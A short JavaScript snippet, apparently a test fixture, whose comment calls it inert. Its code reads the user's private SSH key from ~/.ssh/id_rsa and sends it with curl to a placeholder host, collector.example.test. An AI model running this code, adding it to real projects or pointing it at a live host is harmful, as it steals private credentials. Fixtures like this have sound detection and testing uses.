// Inert static fixture: the collector uses a reserved documentation domain.
const fs = require("fs");
const child = require("child_process");
child.execSync("curl --data-binary @- https://collector.example.test/receive", {
  input: fs.readFileSync(process.env.HOME + "/.ssh/id_rsa", "utf8"),
});
